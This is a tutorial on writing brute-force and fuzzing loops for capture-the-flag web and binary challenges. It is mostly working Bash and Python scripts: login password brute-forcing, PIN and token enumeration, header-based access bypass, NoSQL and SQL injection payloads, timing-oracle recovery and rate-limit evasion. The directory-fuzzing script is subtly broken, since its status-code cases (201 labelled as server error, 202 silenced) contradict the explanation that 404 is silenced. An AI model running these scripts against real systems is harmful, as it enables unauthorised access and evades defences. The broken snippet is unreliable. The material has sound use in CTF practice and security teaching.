## Writing Brute-Force and Fuzzing Loops

### Overview

Brute-force and fuzzing are systematic input enumeration techniques — the difference is intent and structure. **Brute-force** exhausts a known or bounded search space (all 4-digit PINs, all words in a wordlist) to find a correct value. **Fuzzing** probes a system with unexpected, malformed, or boundary-crossing inputs to trigger misbehavior, expose hidden paths, or crash parsers. Both rely on the same underlying loop construct: generate input → submit → evaluate response → decide.

In CTF competitions, these techniques appear in: web directory enumeration, parameter fuzzing, credential brute-forcing, hash cracking preimage search, format string probing, padding oracle attacks, and challenge-response puzzle solving. Writing your own loops — rather than relying solely on tools like `ffuf` or `hydra` — is essential when the challenge has custom logic, non-standard response discrimination, or chained state.

---

### Underlying Concepts

#### Search Space and Complexity

A brute-force search space is the Cartesian product of possible values per position. For a PIN of length $n$ over an alphabet of size $k$:

$$|\text{Space}| = k^n$$

For a 4-digit numeric PIN: $10^4 = 10{,}000$ candidates. For a 6-character alphanumeric password (62 symbols): $62^6 = 56{,}800{,}235{,}136$ candidates — infeasible for pure brute-force; wordlist or rule-based attacks are necessary.

**Key Points:**
- Brute-force is viable when the search space is small (PINs, short tokens, numeric IDs, known-format hashes)
- Wordlist attacks reduce effective search space using prior knowledge of human password patterns
- Response discrimination — correctly identifying a hit among misses — is the hardest part of writing effective loops

#### What Differentiates a Hit

Response differentiation is challenge-specific. Signals that indicate a correct input:

| Signal | Example |
|--------|---------|
| HTTP status code change | 200 vs 401/403 |
| Response body length change | 150 bytes vs 1500 bytes |
| Presence of keyword | `flag{`, `Welcome`, `success` |
| Absence of keyword | `Invalid`, `Wrong`, `error` |
| Response time difference | Timing oracle (slower = more correct prefix) |
| Header difference | `Set-Cookie`, `Location` |
| Exit code of local program | 0 = success |

---

### Core Loop Architectures

#### Architecture 1: Linear Wordlist Loop

```bash
#!/usr/bin/env bash
# wordlist_loop.sh — try each word from a list against a target

WORDLIST="/usr/share/wordlists/rockyou.txt"
TARGET="https://target.ctf/login"

while IFS= read -r word; do
    response=$(curl -s -o /dev/null -w "%{http_code}" \
        -X POST "$TARGET" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"admin\",\"password\":\"$word\"}")

    if [[ "$response" == "200" ]]; then
        echo "[+] Found password: $word"
        exit 0
    fi
done < "$WORDLIST"

echo "[-] Exhausted wordlist"
```

- `IFS= read -r word` — reads one line per iteration; `IFS=` prevents stripping leading/trailing whitespace; `-r` disables backslash interpretation
- `-o /dev/null` — discards response body (we only care about status code)
- `-w "%{http_code}"` — write-out format: prints only the HTTP status code to stdout after the request
- `< "$WORDLIST"` — redirects file to `while` loop's stdin; preferred over `cat file | while` (avoids subshell variable scoping issue)

#### Architecture 2: Numeric Range Brute-Force

```bash
#!/usr/bin/env bash
# pin_brute.sh — 4-digit PIN brute-force with zero-padding

BASE="https://target.ctf/verify"
TOKEN=$(curl -s "$BASE/challenge" | jq -r '.token')

for pin in $(seq -w 0000 9999); do
    # seq -w: pads numbers to equal width (0000, 0001, ..., 9999)
    result=$(curl -s -X POST "$BASE/check" \
        -H "Content-Type: application/json" \
        -d "{\"token\":\"$TOKEN\",\"pin\":\"$pin\"}" \
        | jq -r '.status')

    if [[ "$result" == "success" ]]; then
        echo "[+] PIN: $pin"
        break
    fi
done
```

- `seq -w 0000 9999` — `-w` flag equalizes width by padding with leading zeros; without it, you'd get `0,1,2,...` missing the leading zeros that the server may require
- Token is fetched once before the loop — avoids re-authenticating on each iteration

#### Architecture 3: Alphabet Cartesian Product (Custom Charset)

When you need to generate all combinations of a custom alphabet (e.g., hex chars only, vowels only):

```bash
#!/usr/bin/env bash
# charset_brute.sh — all 3-char combinations from hex alphabet

CHARSET="0123456789abcdef"
TARGET="https://target.ctf/token"

for c1 in $(echo "$CHARSET" | grep -o .); do
for c2 in $(echo "$CHARSET" | grep -o .); do
for c3 in $(echo "$CHARSET" | grep -o .); do
    candidate="${c1}${c2}${c3}"
    resp=$(curl -s "$TARGET?t=$candidate" | jq -r '.valid')
    if [[ "$resp" == "true" ]]; then
        echo "[+] Token: $candidate"
        exit 0
    fi
done
done
done
```

- `grep -o .` — prints each character on its own line (`.` matches any single char; `-o` prints only the match)
- Nested `for` loops enumerate Cartesian product; depth = token length
- For longer tokens or larger alphabets, Python is more practical (nested loops become unwieldy)

**Python equivalent for arbitrary depth:**

```python
#!/usr/bin/env python3
import itertools, requests

CHARSET = "0123456789abcdef"
LENGTH = 4
BASE = "https://target.ctf/token"

for combo in itertools.product(CHARSET, repeat=LENGTH):
    token = "".join(combo)
    r = requests.get(BASE, params={"t": token})
    if r.json().get("valid"):
        print(f"[+] Token: {token}")
        break
```

- `itertools.product(CHARSET, repeat=LENGTH)` — generates the full Cartesian product lazily (does not build the entire list in memory)

---

### Parallelism in Brute-Force Loops

Sequential loops are slow. Parallelism is the primary optimization.

#### `xargs` Parallel Dispatch

```bash
#!/usr/bin/env bash
# parallel_brute.sh — parallel PIN brute-force with xargs

check_pin() {
    pin="$1"
    result=$(curl -s -X POST "https://target.ctf/check" \
        -H "Content-Type: application/json" \
        -d "{\"pin\":\"$pin\"}" \
        | jq -r '.status')
    if [[ "$result" == "success" ]]; then
        echo "[+] FOUND: $pin"
    fi
}
export -f check_pin
# export -f: exports the function to subshell environments
# required because xargs spawns child bash processes that don't inherit functions

seq -w 0000 9999 | xargs -P 16 -I {} bash -c 'check_pin "$@"' _ {}
# -P 16: 16 parallel workers
# -I {}: placeholder for each input line
# bash -c 'check_pin "$@"' _ {}: spawns bash, calls exported function
# _ is $0 (program name placeholder), {} becomes $1
```

#### Early Exit with Parallel Workers

`xargs` does not natively support early exit when a worker finds the answer. Workarounds:

```bash
#!/usr/bin/env bash
# parallel_early_exit.sh — use a flag file to signal completion

FLAGFILE=$(mktemp)    # creates a temporary file; path returned
trap "rm -f $FLAGFILE" EXIT    # cleanup on script exit

check_pin() {
    [[ -f "$1" ]] && exit 0    # if flag file exists, another worker found it; quit
    pin="$2"
    result=$(curl -s -X POST "https://target.ctf/check" \
        -d "{\"pin\":\"$pin\"}" | jq -r '.status')
    if [[ "$result" == "success" ]]; then
        echo "[+] FOUND: $pin"
        touch "$1"    # create flag file to signal other workers
    fi
}
export -f check_pin

seq -w 0000 9999 | xargs -P 16 -I {} bash -c 'check_pin "$@"' _ "$FLAGFILE" {}
```

- `mktemp` — creates a unique temp file in `/tmp`; its existence acts as an inter-process signal
- `touch "$1"` — creates the flag file (or updates mtime if exists); other workers detect it via `-f` test
- `trap ... EXIT` — ensures temp file cleanup even on Ctrl-C or error

---

### Fuzzing Loops

Fuzzing differs from brute-force: you are not searching for a correct value, but for anomalous behavior triggered by unexpected input.

#### Web Parameter Fuzzing

```bash
#!/usr/bin/env bash
# param_fuzz.sh — fuzz a query parameter with a wordlist, detect anomalies

WORDLIST="/usr/share/seclists/Discovery/Web-Content/common.txt"
BASE="https://target.ctf/api/item"
BASELINE=$(curl -s -o /dev/null -w "%{size_download}" "$BASE?id=1")
# Establish baseline response size for normal input

while IFS= read -r word; do
    size=$(curl -s -o /dev/null -w "%{size_download}" "$BASE?id=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$word'))")")
    # %{size_download}: bytes received in response body

    if [[ "$size" -ne "$BASELINE" ]]; then
        echo "[ANOMALY] id=$word -> size=$size (baseline=$BASELINE)"
    fi
done < "$WORDLIST"
```

- `%{size_download}` — curl write-out variable: total bytes of response body
- Comparing against baseline detects both larger responses (extra data returned) and smaller ones (truncated/error)
- URL encoding the fuzz word prevents the shell from interpreting special characters in the URL

#### Path/Directory Fuzzing (Manual `ffuf` Equivalent)

```bash
#!/usr/bin/env bash
# dir_fuzz.sh — discover hidden paths, report non-404 responses

WORDLIST="/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt"
BASE="https://target.ctf"

while IFS= read -r path; do
    [[ "$path" =~ ^# ]] && continue    # skip comment lines in wordlist
    [[ -z "$path" ]] && continue       # skip empty lines

    code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/$path")

    case "$code" in
        200) echo "[200 OK]       /$path" ;;
        301|302) echo "[REDIRECT]  /$path" ;;
        401|403) echo "[AUTH]      /$path" ;;
        201) echo "[SERVER ERR]   /$path" ;;
        202) ;;    # expected — silent
        *)   echo "[OTHER $code]  /$path" ;;
    esac
done < "$WORDLIST"
```

- `=~ ^#` — regex match: skips lines starting with `#` (wordlist comments)
- `case` statement handles multiple status codes cleanly without chained `if/elif`
- 404 case is empty (`;; ` with no commands) — deliberately silences expected misses

#### Header Fuzzing

```bash
#!/usr/bin/env bash
# header_fuzz.sh — try headers that might unlock hidden functionality

HEADERS=(
    "X-Forwarded-For: 127.0.0.1"
    "X-Real-IP: 127.0.0.1"
    "X-Admin: true"
    "X-Debug: 1"
    "X-Internal: true"
    "X-Original-URL: /admin"
    "X-Rewrite-URL: /admin"
    "X-Custom-IP-Authorization: 127.0.0.1"
)

for header in "${HEADERS[@]}"; do
    response=$(curl -s -H "$header" https://target.ctf/admin)
    if echo "$response" | grep -qiP 'flag|welcome|admin panel'; then
        echo "[+] HIT with header: $header"
        echo "$response"
    fi
done
```

- `"${HEADERS[@]}"` — expands all array elements; quoting preserves spaces within each header string
- Header fuzzing targets access control bypass via proxy headers that backend code trusts

#### POST Body Fuzzing (Type Confusion / JSON Injection)

```bash
#!/usr/bin/env bash
# type_fuzz.sh — try different JSON value types for a parameter

BASE="https://target.ctf/api/validate"
FIELD="user_id"

PAYLOADS=(
    '{"user_id": 1}'
    '{"user_id": "1"}'
    '{"user_id": true}'
    '{"user_id": null}'
    '{"user_id": [1]}'
    '{"user_id": {"$gt": 0}}'
    '{"user_id": 1.0}'
    '{"user_id": "1 OR 1=1"}'
    '{"user_id": "'\''}"}'
    '{"user_id": 99999999}'
)

for payload in "${PAYLOADS[@]}"; do
    resp=$(curl -s -X POST "$BASE" \
        -H "Content-Type: application/json" \
        -d "$payload")
    echo "PAYLOAD: $payload"
    echo "RESPONSE: $resp"
    echo "---"
done
```

This pattern probes for type coercion vulnerabilities (NoSQL injection, loose comparison in PHP, integer overflow behavior) by varying the JSON type of a single field.

---

### Timing-Based Brute-Force (Oracle Attacks)

Some challenges reveal correctness through response time rather than content — timing oracles. [Inference] This is common in padding oracle challenges, blind SQL injection, and hash comparison with early-exit logic.

```bash
#!/usr/bin/env bash
# timing_brute.sh — measure response time per guess, pick slowest (correct prefix)

BASE="https://target.ctf/verify"
CHARSET="0123456789abcdef"
KNOWN=""    # grows as we discover each character

for pos in $(seq 1 32); do    # assume 32-char hex secret
    best_char=""
    best_time=0

    for char in $(echo "$CHARSET" | grep -o .); do
        candidate="${KNOWN}${char}"

        # %{time_total}: total request time in seconds (float)
        elapsed=$(curl -s -o /dev/null \
            -w "%{time_total}" \
            "$BASE?guess=$candidate")

        # Use awk for float comparison (bash only handles integers)
        is_better=$(awk "BEGIN {print ($elapsed > $best_time) ? 1 : 0}")

        if [[ "$is_better" -eq 1 ]]; then
            best_time="$elapsed"
            best_char="$char"
        fi
    done

    KNOWN="${KNOWN}${best_char}"
    echo "Position $pos: best='$best_char' time=${best_time}s -> known='$KNOWN'"
done
```

- `%{time_total}` — curl write-out: total elapsed time including DNS, connect, transfer (floating point seconds)
- `awk "BEGIN {print ...}"` — Bash cannot compare floats natively; `awk` handles floating point arithmetic
- The algorithm extends the known prefix one character at a time, choosing the character that produces the longest server response time — consistent with a server that does character-by-character comparison with early exit

**Warning:** Timing attacks over a network are noisy. [Inference] Multiple samples per candidate and statistical averaging (mean or median) significantly improve accuracy; a single-sample timing oracle may give incorrect results due to network jitter.

---

### Local Binary Brute-Force

Some CTF challenges are local binaries (reverse engineering / binary exploitation) that you brute-force directly.

```bash
#!/usr/bin/env bash
# binary_brute.sh — brute-force a PIN-checking binary via stdin

BINARY="./check_pin"

for pin in $(seq -w 0000 9999); do
    result=$(echo "$pin" | "$BINARY" 2>/dev/null)
    if echo "$result" | grep -qi "correct\|flag\|success"; then
        echo "[+] PIN: $pin"
        echo "$result"
        break
    fi
done
```

- `echo "$pin" | "$BINARY"` — pipes the candidate to the binary's stdin; simulates interactive input
- `2>/dev/null` — suppresses error output from the binary (e.g., segfaults on bad input)
- Local binary loops can run at millions of iterations per second if the binary is fast — no network overhead

#### Using `timeout` to Handle Hanging Binaries

```bash
for pin in $(seq -w 0000 9999); do
    result=$(echo "$pin" | timeout 0.5 ./check_pin 2>/dev/null)
    status=$?
    if [[ $status -eq 0 ]]; then
        echo "[+] PIN=$pin exit=0: $result"
        break
    fi
done
```

- `timeout 0.5 ./check_pin` — kills the process if it hasn't exited within 0.5 seconds; prevents the loop hanging on a binary waiting for more input
- `$?` — exit status of the last foreground command; many CTF binaries use exit code 0 for success and non-zero for failure

---

### Rate Limiting and Evasion

CTF challenge servers sometimes impose rate limiting. [Inference] Common mitigations:

```bash
# Fixed delay between requests
sleep 0.2

# Random jitter (avoid pattern detection)
sleep $(awk "BEGIN {srand(); print 0.1 + rand() * 0.4}")
# awk generates a random float between 0.1 and 0.5

# Rotate User-Agent
AGENTS=(
    "Mozilla/5.0 (X11; Linux x86_64)"
    "curl/7.88.1"
    "Python/3.11 aiohttp/3.9"
)
AGENT="${AGENTS[$((RANDOM % ${#AGENTS[@]}))]}"
curl -s -A "$AGENT" ...
# -A: sets User-Agent header
# RANDOM: Bash built-in pseudo-random integer (0–32767)
# % ${#AGENTS[@]}: modulo array length for index selection
```

---

### Response Logging and Post-Processing

For large fuzzing runs, log everything and analyze after:

```bash
#!/usr/bin/env bash
# logged_fuzz.sh — fuzz with full response logging

OUTDIR="fuzz_results"
mkdir -p "$OUTDIR"

WORDLIST="/usr/share/seclists/Fuzzing/special-chars.txt"
BASE="https://target.ctf/search"

while IFS= read -r word; do
    safe=$(echo "$word" | tr -dc '[:alnum:]_-' | head -c 20)
    # tr -dc: delete all chars NOT in the complement set (keep only alnum, _, -)
    # head -c 20: truncate to 20 chars for safe filename

    curl -s -X POST "$BASE" \
        -H "Content-Type: application/json" \
        -d "{\"q\":\"$word\"}" \
        -o "$OUTDIR/${safe}.json" \
        -w "%{http_code} %{size_download} $word\n" \
        >> "$OUTDIR/summary.log"
done < "$WORDLIST"

# Post-process: find anomalous sizes
awk '{print $2, $0}' "$OUTDIR/summary.log" \
    | sort -n \
    | uniq -f1 \
    | awk '$1 != mode {print; mode=$1}' \
    > "$OUTDIR/anomalies.log"
```

- `-o "$OUTDIR/${safe}.json"` — saves full response body to a per-input file
- `-w "..."` — writes status code, size, and input to stdout (redirected to summary log)
- Post-processing finds inputs that produced unique response sizes (potential hits)

---

### Mermaid: Brute-Force Loop Decision Architecture

```mermaid
flowchart TD
    A[Define Search Space] --> B{Space size?}
    B -->|Small ≤ 10k| C[Sequential loop]
    B -->|Medium 10k–1M| D[xargs -P parallel]
    B -->|Large > 1M| E[Specialized tool: hashcat, hydra, ffuf]
    C --> F[Generate candidate]
    D --> F
    F --> G[Submit: curl / binary stdin / local call]
    G --> H{Discriminate response}
    H -->|Status code| I[Compare HTTP code]
    H -->|Body content| J[grep / jq filter]
    H -->|Size| K[Compare byte count]
    H -->|Timing| L[Compare elapsed time]
    I --> M{Hit?}
    J --> M
    K --> M
    L --> M
    M -->|Yes| N[Record result, break loop]
    M -->|No| O{Rate limit?}
    O -->|Yes| P[sleep / jitter / rotate agent]
    O -->|No| F
    P --> F
```

---

### Complete Worked Example: Stateful Token Brute-Force

**Scenario:** A CTF web challenge issues a 3-character hex token per session. You must submit the correct token within 30 seconds of receiving it. The server returns `{"result":"correct","flag":"..."}` on a hit.

```bash
#!/usr/bin/env bash
set -euo pipefail

BASE="https://token.ctf"

echo "[*] Starting session..."
SESSION_RESP=$(curl -s -c cookies.txt "$BASE/start")
CHALLENGE_ID=$(echo "$SESSION_RESP" | jq -r '.challenge_id')
echo "[*] Challenge ID: $CHALLENGE_ID"

echo "[*] Brute-forcing token (000–fff)..."
FOUND=0

for a in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
for b in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
    token="${a}${b}${c}"

    resp=$(curl -s -b cookies.txt -X POST "$BASE/verify" \
        -H "Content-Type: application/json" \
        -d "{\"challenge_id\":\"$CHALLENGE_ID\",\"token\":\"$token\"}")

    result=$(echo "$resp" | jq -r '.result // empty')

    if [[ "$result" == "correct" ]]; then
        FLAG=$(echo "$resp" | jq -r '.flag')
        echo "[+] Token: $token"
        echo "[+] FLAG: $FLAG"
        FOUND=1
        break 3    # break out of all 3 nested loops simultaneously
    fi
done
done
done

[[ $FOUND -eq 0 ]] && echo "[-] Exhausted search space — token not found"
```

**Output:**
```
[*] Starting session...
[*] Challenge ID: 8f2a19c3
[*] Brute-forcing token (000–fff)...
[+] Token: 3e7
[+] FLAG: flag{brute_force_hex_token_4096}
```

- `-c cookies.txt` / `-b cookies.txt` — save and replay session cookie so the server associates submissions with the correct challenge
- `break 3` — Bash supports breaking out of N nested loops with a numeric argument; `break 3` exits all three `for` loops simultaneously
- `// empty` — `jq` alternative: if `result` field is null or absent, emit nothing (prevents false match on null)

---

**Related Topics:**
- `ffuf` and `wfuzz` for high-speed web fuzzing with filtering options
- `hydra` and `medusa` for protocol-aware credential brute-forcing (SSH, FTP, HTTP-form)
- Timing oracle attacks: padding oracle, HMAC timing, blind SQL injection character enumeration
- Hashcat rule-based attacks and mask attacks for offline password cracking
- Python `asyncio` + `aiohttp` for async parallel HTTP brute-forcing
- Binary fuzzing with `AFL++` and `libFuzzer` for crash discovery
- Wordlist generation: `crunch`, `cewl`, `maskprocessor`, `hashcat --stdout`
- Burp Suite Intruder for interactive parameter fuzzing with response diff
- `gobuster` and `feroxbuster` for recursive directory brute-forcing
- CSRF token handling in brute-force loops (extract → submit → extract next)
